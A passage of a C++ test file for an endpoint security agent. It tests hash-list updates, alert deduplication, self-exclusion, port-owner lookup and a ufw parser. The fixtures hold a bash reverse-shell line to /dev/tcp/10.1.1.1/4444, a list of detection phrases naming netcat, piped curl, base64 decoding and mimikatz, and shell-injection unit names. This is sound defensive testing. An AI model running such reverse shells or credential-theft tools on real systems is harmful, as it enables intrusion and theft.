        fp.failNext = true; CHECK(!ok(send(a, 75, "isolate", json::object())) && !a.isolated());                                                      // nft failure: not marked isolated
        CHECK(ok(send(a, 76, "isolate", json::object())) && a.isolated()); fp.failNext = true; CHECK(!ok(send(a, 77, "unisolate", json::object())) && a.isolated());   // could not lift: still reported isolated, will retry
        now += 1000; a.tick(); CHECK(!a.isolated());
        { AgentConfig c2 = cfg; c2.consoleIp = ""; Agent b(c2, fp, clock); mk(b); CHECK(err(send(b, 1000, "isolate", json::object())) == "console address missing"); }
        // restart: command ids, hash list and watched folders persist; isolation survives only while its timer is valid
        CHECK(ok(send(a, 80, "isolate", {{"revert_after_s", 300}})));
        // ---- labelled, chunked known-bad list (NEXT_TASK_7 step 1): versions, parts, integrity, persistence, rescan, wording
        {
            AgentConfig cn = cfg; cn.stateDir = sd + "/state_list"; cn.logFile = sd + "/list.log"; Agent n(cn, fp, clock); CHECK(mk(n)); long long id = 0; auto nsend = [&](const std::string& cmd, json args) { return send(n, ++id, cmd, args); };
            std::map<std::string, std::string> L1{{kh, "Demo malware"}, {std::string(64, 'a'), "Mirai"}, {std::string(64, 'b'), "Gafgyt"}};
            const std::string ver = hashlistVersion(L1);
            CHECK(ver.size() == 16 && ver.find_first_not_of("0123456789abcdef") == std::string::npos && hashlistVersion({}) == n.listVersion() && hashlistVersion({}) != ver);
            { std::map<std::string, std::string> o2; o2[std::string(64, 'b')] = "Gafgyt"; o2[kh] = "Demo malware"; o2[std::string(64, 'a')] = "Mirai"; CHECK(hashlistVersion(o2) == ver); auto o3 = L1; o3[kh] = "Other"; CHECK(hashlistVersion(o3) != ver); }      // order does not matter; a label change does
            CHECK(json::parse(n.heartbeatLine())["list"] == n.listVersion() && json::parse(n.helloLine("nonce"))["list"] == n.listVersion());                                   // the Console learns the version from hello and every heartbeat
            auto part = [&](long long p, long long of, const std::vector<std::pair<std::string, std::string>>& es, const std::string& version) { json e = json::array(); for (auto& kv : es) e.push_back(json::array({kv.first, kv.second})); return json{{"version", version}, {"part", p}, {"parts", of}, {"entries", e}}; };
            // out-of-order and wrong-version parts are refused, the old (empty) list is kept
            CHECK(!ok(nsend("update_hashlist", part(2, 2, {{std::string(64, 'b'), "Gafgyt"}}, ver))) && n.hashCount() == 0);
            CHECK(ok(nsend("update_hashlist", part(1, 2, {{kh, "Demo malware"}, {std::string(64, 'a'), "Mirai"}}, ver))) && n.hashCount() == 0);                          // stored but not active yet
            CHECK(!ok(nsend("update_hashlist", part(2, 2, {{std::string(64, 'b'), "Gafgyt"}}, "0123456789abcdef"))) && n.hashCount() == 0);                                      // another version in the middle: discarded
            CHECK(!ok(nsend("update_hashlist", part(2, 2, {{std::string(64, 'b'), "Gafgyt"}}, ver))) && n.hashCount() == 0);                                                      // the staging was thrown away, so part 2 alone is refused
            // a list that does not match its version is never applied
            CHECK(ok(nsend("update_hashlist", part(1, 2, {{kh, "Demo malware"}}, ver)))); { json r = json::parse(nsend("update_hashlist", part(2, 2, {{std::string(64, 'c'), "Tampered"}}, ver))); CHECK(!r["ok"].get<bool>() && r["error"].get<std::string>().find("did not match") != std::string::npos && n.hashCount() == 0); }
            // the real update: two parts, committed on the last one, then every watched file is checked once
            size_t before = n.pendingAlerts().size();
            CHECK(ok(nsend("update_hashlist", part(1, 2, {{kh, "Demo malware"}, {std::string(64, 'a'), "Mirai"}}, ver))) && n.hashCount() == 0);
            json fin = json::parse(nsend("update_hashlist", part(2, 2, {{std::string(64, 'b'), "Gafgyt"}}, ver)));
            CHECK(fin["ok"].get<bool>() && n.hashCount() == 3 && n.listVersion() == ver && fin["version"] == ver && fin["count"] == 3 && fin["rescanned"].get<int>() >= 1 && fin["matches"].get<int>() >= 1);
            CHECK(n.pendingAlerts().size() == before + 1);
            { json m = json::parse(n.pendingAlerts().back().json); CHECK(m["sha256"] == kh && m["reason"].get<std::string>() == "Hash match: known-bad list (Demo malware)"); }                  // the label is in the alert
            // it survives a restart, with its labels
            { Agent r2(cn, fp, clock); CHECK(mk(r2) && r2.hashCount() == 3 && r2.listVersion() == ver && json::parse(r2.heartbeatLine())["list"] == ver); }
            // protocol validation
            CHECK(!ok(nsend("update_hashlist", part(1, 101, {}, ver))) && !ok(nsend("update_hashlist", part(0, 2, {}, ver))) && !ok(nsend("update_hashlist", part(3, 2, {}, ver))) && !ok(nsend("update_hashlist", part(1, 1, {{"zz", "x"}}, ver))));
            CHECK(!ok(nsend("update_hashlist", part(1, 1, {{std::string(64, 'd'), ""}}, ver))) && !ok(nsend("update_hashlist", part(1, 1, {{std::string(64, 'd'), std::string(61, 'x')}}, ver))) && !ok(nsend("update_hashlist", part(1, 1, {{std::string(64, 'd'), "bad\nlabel"}}, ver))));
            CHECK(!ok(nsend("update_hashlist", part(1, 1, {}, "short"))) && !ok(nsend("update_hashlist", json{{"version", ver}, {"part", 1}, {"parts", 1}, {"entries", json::array()}, {"extra", 1}})));
            { std::vector<std::pair<std::string, std::string>> many; for (int i = 0; i < 6001; i++) { char b[65]; snprintf(b, sizeof b, "%064x", i + 1); many.push_back({b, "x"}); } CHECK(!ok(nsend("update_hashlist", part(1, 1, many, ver))) && n.hashCount() == 3); }
            // an old-style push (a plain list of hashes) still works, with a generic label
            { std::string h = std::string(64, 'e'); CHECK(ok(nsend("update_hashlist", {{"hashes", json::array({h})}})) && n.hashCount() == 1 && n.listVersion() == hashlistVersion({{h, "known-bad list"}})); }
        }
        // ---- the Agent's own files are never reported, alerts are not repeated (bug found in the step 1 manual check)
        {
            const std::string SHELL = "#!/bin/bash\nbash -i >& /dev/tcp/10.1.1.1/4444 0>&1\n";            // text that the content rules flag (harmless: it is only text)
            std::string d = wd + "/selfcheck"; mkdir(d.c_str(), 0755); std::string exeP = sd + "/fake-agent-exe", helperP = sd + "/fake-helper";
            writeFile(exeP, SHELL + "# agent build 1\n"); writeFile(helperP, SHELL + "# helper v1\n");
            AgentConfig cs = cfg; cs.stateDir = sd + "/state_self"; cs.logFile = sd + "/self.log"; cs.selfExe = exeP; cs.selfFiles = {helperP};
            Agent sa(cs, fp, clock); CHECK(mk(sa)); long long sid = 0; auto ssend = [&](Agent& ag, const std::string& cmd, json args) { return send(ag, ++sid, cmd, args); };
            { ScanOptions none; CHECK(scanBytes("/x/anything", SHELL, SHELL.size(), std::string(64, 'a'), none).suspicious); }                // sanity: the text really is flagged
            // 1. copies of the running program and of the installed helper, anywhere in a watched folder: not reported (matched by SHA-256, not by name or folder)
            writeFile(d + "/copy_of_agent", readF(exeP)); writeFile(d + "/some_other_name.bin", readF(helperP)); size_t q0 = sa.pendingAlerts().size();
            sa.onFileReady(d + "/copy_of_agent"); sa.onFileReady(d + "/some_other_name.bin"); CHECK(sa.pendingAlerts().size() == q0);
            // 2. the exclusion is exact: other bytes with the same phrases, a file NAMED like the Agent, a file one byte different: all reported
            writeFile(d + "/cyberchowki-agent", SHELL + "# not the agent\n"); sa.onFileReady(d + "/cyberchowki-agent"); CHECK(sa.pendingAlerts().size() == q0 + 1);
            writeFile(d + "/almost_agent", readF(exeP) + " "); sa.onFileReady(d + "/almost_agent"); CHECK(sa.pendingAlerts().size() == q0 + 2);
            // 3. folder scan and list rescan skip the Agent's files too, and do not repeat the alerts above
            { json j = json::parse(ssend(sa, "scan_folder", {{"path", d}})); CHECK(j["ok"].get<bool>() && j["matches"].size() == 2 && sa.pendingAlerts().size() == q0 + 2); }      // copy_of_agent and the helper copy are not "matches"; the two others are, but already reported
            { std::string lh = std::string(64, '1'); CHECK(ok(ssend(sa, "update_hashlist", {{"hashes", json::array({lh})}})) && sa.pendingAlerts().size() == q0 + 2); }                   // a list update's rescan neither flags the Agent's files nor repeats alerts
            // 4. the installed helper is replaced by a new version: the NEW content is excluded, and so are older copies of the Agent's own files it has had (a leftover copy of the old version is not malware either)
            usleep(30000); writeFile(helperP, SHELL + "# helper v2\n"); writeFile(d + "/helper_v2_copy", readF(helperP)); sa.onFileReady(d + "/helper_v2_copy"); CHECK(sa.pendingAlerts().size() == q0 + 2);
            writeFile(d + "/helper_v1_copy", SHELL + "# helper v1\n"); sa.onFileReady(d + "/helper_v1_copy"); CHECK(sa.pendingAlerts().size() == q0 + 2);
            writeFile(d + "/helper_v3_never_installed", SHELL + "# helper v3\n"); sa.onFileReady(d + "/helper_v3_never_installed"); CHECK(sa.pendingAlerts().size() == q0 + 3);              // exact: a version it never had is still reported
            { Agent s3(cs, fp, clock); CHECK(mk(s3)); size_t b = s3.pendingAlerts().size(); s3.onFileReady(d + "/helper_v1_copy"); s3.onFileReady(d + "/copy_of_agent"); CHECK(s3.pendingAlerts().size() == b); }   // remembered across a restart
            // 5. one alert per file path and hash: repeated events, repeated scans, an hour later, acknowledged, after a restart: still one
            writeFile(d + "/x.sh", SHELL); size_t q1 = sa.pendingAlerts().size(); sa.onFileReady(d + "/x.sh"); CHECK(sa.pendingAlerts().size() == q1 + 1);
            std::string xid = sa.pendingAlerts().back().alertId;
            for (int i = 0; i < 3; i++) sa.onFileReady(d + "/x.sh"); ssend(sa, "scan_folder", {{"path", d}}); { const long long keep = now; now += 3600; sa.onFileReady(d + "/x.sh"); now = keep; } CHECK(sa.pendingAlerts().size() == q1 + 1);          // an hour later: still one (the shared test clock is put back)
            sa.handleLine(makeAck(xid, KEY).dump()); CHECK(sa.pendingAlerts().size() == q1); sa.onFileReady(d + "/x.sh"); ssend(sa, "scan_folder", {{"path", d}}); CHECK(sa.pendingAlerts().size() == q1);      // handled (acknowledged): still not repeated
            { Agent s2(cs, fp, clock); CHECK(mk(s2)); size_t b = s2.pendingAlerts().size(); s2.onFileReady(d + "/x.sh"); s2.onFileReady(d + "/cyberchowki-agent"); CHECK(s2.pendingAlerts().size() == b); }   // a restart does not forget what was reported
            // 6. a modified file (new hash) is a new event; a file deleted and created again is a new event
            writeFile(d + "/x.sh", SHELL + "# changed\n"); sa.onFileReady(d + "/x.sh"); CHECK(sa.pendingAlerts().size() == q1 + 1);
            remove((d + "/x.sh").c_str()); usleep(30000); writeFile(d + "/x.sh", SHELL + "# changed\n"); sa.onFileReady(d + "/x.sh"); CHECK(sa.pendingAlerts().size() == q1 + 2);
            sa.onFileReady(d + "/x.sh"); CHECK(sa.pendingAlerts().size() == q1 + 2);
            // 7. quarantined and put back (or created again): reported again, because it is a new event
            { json qr = json::parse(ssend(sa, "quarantine_file", {{"path", d + "/x.sh"}})); CHECK(qr["ok"].get<bool>()); writeFile(d + "/x.sh", SHELL + "# changed\n"); sa.onFileReady(d + "/x.sh"); CHECK(sa.pendingAlerts().size() == q1 + 3); }
            // the memory of reported files is private and bounded
            { struct stat st2; CHECK(stat((cs.stateDir + "/alert_seen.json").c_str(), &st2) == 0 && (st2.st_mode & 0777) == 0600); }
        }
        { Agent b(cfg, fp, clock); CHECK(mk(b) && b.isolated() && b.hashCount() == 1 && b.watchedDirs().size() == 2); CHECK(!ok(send(b, 80, "report", json::object())) && !ok(send(b, 5, "report", json::object())));   // replay after restart refused
          size_t n0 = fp.scripts.size(); now += 301; Agent c(cfg, fp, clock); CHECK(mk(c) && !c.isolated() && fp.scripts.size() == n0 + 1 && fp.scripts.back().find("delete table") != std::string::npos); }   // expired while the Agent was down: lifted at start
        { std::string log = readF(cfg.logFile); CHECK(log.find("cmd=quarantine_file") != std::string::npos && log.find("REJECTED") != std::string::npos && log.find("ALERT") != std::string::npos && log.find("isolation lifted automatically") != std::string::npos); stat(cfg.logFile.c_str(), &st); CHECK((st.st_mode & 0777) == 0600); }
        { json h = json::parse(a.helloLine("nonce123")); CHECK(h["type"] == "hello" && h["device"] == "dev-1" && h["mac"] == cc::helloMac(KEY, "nonce123", "dev-1") && h["ip"] == "192.168.100.20" && h["v"] == 1); CHECK(h.dump().find(KEY) == std::string::npos);
          json hb = json::parse(a.heartbeatLine()); CHECK(hb["type"] == "heartbeat" && hb["ts"] == now); }
        system(sh("rm -rf '" + sd + "'").c_str());
    }
    system(sh("rm -rf '" + base + "' '" + outside + "'").c_str());
#ifdef CC_AGENT_BIN
    {   // the built Agent executable must not contain its detection phrases as readable text (hardening: it would otherwise look like malware to a text scan; the hash exclusion is the real fix)
        std::string bin = readF(CC_AGENT_BIN); CHECK(bin.size() > 100000); for (auto& c : bin) c = (char)tolower((unsigned char)c);
        for (const char* ph : {"/dev/tcp/", "bash -i", "sh -i", "nc -e /bin/", "ncat -e", "nc.exe -e", "curl ", "wget ", "| sh", "|sh", "| bash", "|bash", "base64 -d", " -enc ", "-encodedcommand", "-nop -w hidden", "invoke-expression", "downloadstring", "eval(base64_decode(", "eval(gzinflate(", "mimikatz", "sekurlsa::"})
            { const bool found = bin.find(ph) != std::string::npos; if (found) printf("  the Agent executable contains the phrase: %s\n", ph); CHECK(!found); }
    }
#endif
    // ---------------------------------------------------------------- the real Linux platform (NEXT_TASK_9): a real process holds a real listening socket
    {   auto plat = makeLinuxPlatform();
        auto listenOn = [&](int& port) { int fd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0); sockaddr_in a{}; a.sin_family = AF_INET; a.sin_addr.s_addr = htonl(INADDR_LOOPBACK); a.sin_port = 0; int one = 1; setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof one);
            if (bind(fd, (sockaddr*)&a, sizeof a) != 0 || listen(fd, 4) != 0) { close(fd); return -1; } socklen_t l = sizeof a; getsockname(fd, (sockaddr*)&a, &l); port = ntohs(a.sin_port); return fd; };
        int port = 0; int fd = listenOn(port); CHECK(fd >= 0 && port > 0);
        // our OWN process listens: the Agent would refuse it (it is the Agent itself)
        { auto owners = plat->portOwners("tcp", port); CHECK(owners.size() == 1 && owners[0].pid == (int)getpid() && !owners[0].program.empty() && plat->selfPid() == (int)getpid());
          CHECK(stopRefusal("tcp", port, owners[0], plat->selfPid()).find("Agent itself") != std::string::npos);
          json all = json::parse(plat->listeningSockets()); bool found = false; for (auto& e : all) if (e["proto"] == "tcp" && e["port"] == port) { found = true; CHECK(e["pid"] == (int)getpid() && e["program"].is_string() && !e["program"].get<std::string>().empty()); } CHECK(found); }
        // a CHILD process keeps the socket (the parent closes its copy): the platform names the child, stops it, and the port is free
        pid_t child = fork(); if (child == 0) { for (;;) pause(); _exit(0); }
        close(fd); usleep(200000);
        { auto owners = plat->portOwners("tcp", port); CHECK(owners.size() == 1 && owners[0].pid == (int)child && stopRefusal("tcp", port, owners[0], plat->selfPid()).empty());
          json all = json::parse(plat->listeningSockets()); bool found = false; for (auto& e : all) if (e["proto"] == "tcp" && e["port"] == port) { found = true; CHECK(e["pid"] == (int)child); } CHECK(found);
          std::string e; CHECK(plat->stopPid((int)child, e)); waitpid(child, nullptr, 0); CHECK(plat->portOwners("tcp", port).empty()); }
        // ---- UDP (NEXT_TASK_10 Fix D): a bound UDP socket, and a "nc -u -l" style one that connect()ed to its first sender (state 01), are both listeners with their program; stop works
        {   auto udpBind = [&](int want, int& port) { int u = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0); sockaddr_in a{}; a.sin_family = AF_INET; a.sin_addr.s_addr = htonl(INADDR_LOOPBACK); a.sin_port = htons((uint16_t)want); if (bind(u, (sockaddr*)&a, sizeof a) != 0) { close(u); return -1; } socklen_t l = sizeof a; getsockname(u, (sockaddr*)&a, &l); port = ntohs(a.sin_port); return u; };
            int p1 = 0; int u1 = udpBind(0, p1); CHECK(u1 >= 0 && p1 > 0);
            { auto owners = plat->portOwners("udp", p1); CHECK(owners.size() == 1 && owners[0].pid == (int)getpid() && !owners[0].program.empty());
              json all = json::parse(plat->listeningSockets()); bool found = false; for (auto& e : all) if (e["proto"] == "udp" && e["port"] == p1) { found = true; CHECK(e["pid"] == (int)getpid() && e["loop"] == true); } CHECK(found); }
            close(u1);
            int low = 32768; { std::ifstream f("/proc/sys/net/ipv4/ip_local_port_range"); int a = 0, b = 0; if (f >> a >> b) low = a; }
            int p2 = 0, u2 = -1; if (low > 21000) for (int cand = 20000; cand < 21000 && u2 < 0; cand++) u2 = udpBind(cand, p2);
            if (u2 >= 0) {
                int peerPort = 0; int peer = udpBind(0, peerPort); sockaddr_in pa{}; pa.sin_family = AF_INET; pa.sin_addr.s_addr = htonl(INADDR_LOOPBACK); pa.sin_port = htons((uint16_t)peerPort); CHECK(connect(u2, (sockaddr*)&pa, sizeof pa) == 0);   // like nc after the first datagram
                pid_t kid = fork(); if (kid == 0) { for (;;) pause(); _exit(0); }
                close(u2); usleep(200000);
                auto owners = plat->portOwners("udp", p2); CHECK(owners.size() == 1 && owners[0].pid == (int)kid && stopRefusal("udp", p2, owners[0], plat->selfPid()).empty());
                json all = json::parse(plat->listeningSockets()); bool found = false; for (auto& e : all) if (e["proto"] == "udp" && e["port"] == p2) { found = true; CHECK(e["pid"] == (int)kid); } CHECK(found);
                std::string e; CHECK(plat->stopPid((int)kid, e)); waitpid(kid, nullptr, 0); CHECK(plat->portOwners("udp", p2).empty()); close(peer);
            }
        }
        { std::string e; CHECK(!plat->stopPid(1, e) && !plat->stopPid(0, e) && !plat->stopPid((int)getpid(), e)); }                                          // never init, never ourselves
        { std::string e; for (const char* bad : {"", "x", "a b.service", "x;rm.service", "../x.service", "apache2", "apache2.socket"}) CHECK(!plat->stopUnit(bad, e)); }
        CHECK(plat->portOwners("udp", 1).empty());
    }
    {   // ---------------------------------------------------------------- NEXT_TASK_14: the read-only ufw view (parser of "ufw status", and the report that carries it)
        const std::string active = "Status: active\n\nTo                         Action      From\n--                         ------      ----\n22/tcp                     ALLOW       Anywhere\n80                         ALLOW       Anywhere\n8080/tcp                   ALLOW       192.168.100.10\n5353/udp                   ALLOW       Anywhere\n6000:6010/tcp              ALLOW       Anywhere\n80,443/tcp                 ALLOW       Anywhere\n23/tcp                     DENY        Anywhere\n22/tcp (v6)                ALLOW       Anywhere (v6)\n9090/tcp (v6)              ALLOW       Anywhere (v6)\n25/tcp                     ALLOW OUT   Anywhere\n";
        json j = json::parse(ca::parseUfwStatus(active)); CHECK(j["installed"] == true && j["active"] == true && j["complete"] == true);
        auto has = [&](const json& jj, const char* proto, int port) { for (auto& e : jj["allow"]) if (e["proto"] == proto && e["port"].get<int>() <= port && e.value("to", e["port"].get<int>()) >= port) return true; return false; };
        CHECK(has(j, "tcp", 22) && has(j, "tcp", 80) && has(j, "udp", 80) && has(j, "tcp", 8080) && has(j, "udp", 5353) && !has(j, "tcp", 5353) && has(j, "tcp", 6005) && !has(j, "tcp", 6011) && has(j, "tcp", 443) && !has(j, "udp", 443));   // no proto = tcp and udp; a port list and a range are read
        CHECK(has(j, "tcp", 9090));                                                                                                          // an IPv6 rule counts
        CHECK(!has(j, "tcp", 23) && !has(j, "tcp", 25));                                                                                     // DENY and ALLOW OUT are not "traffic let in"
        json in = json::parse(ca::parseUfwStatus("Status: inactive\n")); CHECK(in["active"] == false && in["allow"].empty() && in["installed"] == true);
        json odd = json::parse(ca::parseUfwStatus("Status: active\n\nTo   Action   From\n--   ------   ----\nOpenSSH    ALLOW    Anywhere\n80/tcp    ALLOW    Anywhere\n")); CHECK(odd["complete"] == false && has(odd, "tcp", 80));   // an application profile cannot be read as a port: the list is marked incomplete
        CHECK(ca::parseUfwStatus("ERROR: you need to be root").empty() && ca::parseUfwStatus("").empty());                                 // not ufw's output: unknown
        struct UfwPlat : FakePlatform { std::string text; std::string ufwStatusText() override { return text; } };
        std::string sd = mkdtemp_("/tmp/cc_agent_u_"); UfwPlat up; AgentConfig cfg; cfg.deviceId = "dev-1"; cfg.deviceKey = KEY; cfg.consoleIp = "192.168.100.10"; cfg.consolePort = 8443; cfg.stateDir = sd + "/state"; cfg.logFile = sd + "/agent.log"; cfg.watchedDirs = {};
        long long now = NOW; auto clock = [&] { return now; }; Agent a(cfg, up, clock); std::string e; CHECK(a.start(&e)); long long id = 100;
        auto report = [&] { json r = json::parse(a.handleLine(buildCommand(KEY, ++id, now, "report", json::object()).dump())); return r; };
        up.text = active; { json r = report(); CHECK(r["ok"] == true && r["ufw"].is_object() && r["ufw"]["active"] == true && has(r["ufw"], "tcp", 8080)); }
        up.text = "none"; { json r = report(); CHECK(r["ufw"].is_object() && r["ufw"]["installed"] == false && r["ufw"]["active"] == false); }
        up.text = ""; { json r = report(); CHECK(r["ok"] == true && r["ufw"].is_null() && r["listening"].is_array()); }               // cannot be read: no ufw data, the rest of the report is unchanged
        system(("rm -rf '" + sd + "'").c_str());
    }
    printf("%d checks, %d failed\n", total, fails); return fails ? 1 : 0;
}
